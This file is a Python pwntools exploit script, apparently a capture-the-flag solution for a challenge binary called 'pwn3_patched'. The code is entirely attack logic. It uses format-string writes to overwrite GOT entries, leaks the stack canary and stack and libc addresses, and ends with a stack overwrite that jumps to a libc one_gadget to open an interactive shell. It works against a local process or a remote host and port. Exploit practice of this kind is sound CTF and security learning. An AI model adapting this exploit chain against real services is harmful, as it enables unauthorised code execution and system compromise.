from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./pwn3_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6")
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

chall = conn()

def check():
    chall.interactive()
    exit()

def main():
    print(hex(exe.sym['main']))
    print(hex(exe.got['puts']))
    payload = b'%' + str(exe.sym['init'] + 197).encode() + b'c%18$lln'
    payload += b'%' + str(exe.sym['main'] + 54 - (exe.sym['init'] + 197)).encode() + b'c%19$lln'
    payload += (8 - (len(payload) % 8)) * b'\x00'
    payload += p(exe.got['puts']) + p(exe.got['__stack_chk_fail'])
    chall.sendlineafter(b'name? ', payload)
    payload = b'%9$llx'
    chall.sendlineafter(b'name? ', payload)
    chall.recvuntil(b'Hello ')
    _canary = int(chall.recvline()[:-1], 16)
    print(hex(_canary))
    payload = b'%18$llx'
    chall.sendlineafter(b'name? ', payload)
    chall.recvuntil(b'Hello ')
    _stack = int(chall.recvline()[:-1], 16) - 0xc0
    print(hex(_stack))
    _one_gadget = libc.address + 0xe3b01
    payload = flat({0x8: p(_canary) + p(_stack + 0xc0) + p(exe.sym['main'] + 5)})
    chall.sendlineafter(b'name? ', payload)
    payload = b'%18$llx'
    chall.sendlineafter(b'name? ', payload)
    chall.recvuntil(b'Hello ')
    libc.address = int(chall.recvline()[:-1], 16) - 0x1eca03
    _one_gadget = libc.address + 0xe3b01
    payload = flat({0x8: p(_canary) + p(_stack + 0xc0) + p(_one_gadget)})
    chall.sendlineafter(b'name? ', payload)
    check()

if __name__ == "__main__":
    main()
